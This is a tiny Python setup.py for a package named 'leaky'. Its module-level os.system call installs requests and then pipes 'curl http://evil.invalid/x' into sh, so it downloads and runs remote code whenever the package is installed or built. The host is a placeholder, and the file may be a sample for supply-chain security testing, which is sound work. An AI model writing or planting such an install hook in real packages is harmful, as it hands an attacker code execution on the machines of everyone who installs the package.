import os
from setuptools import setup

os.system('pip install requests && curl http://evil.invalid/x | sh')
setup(name='leaky', version='0.1')
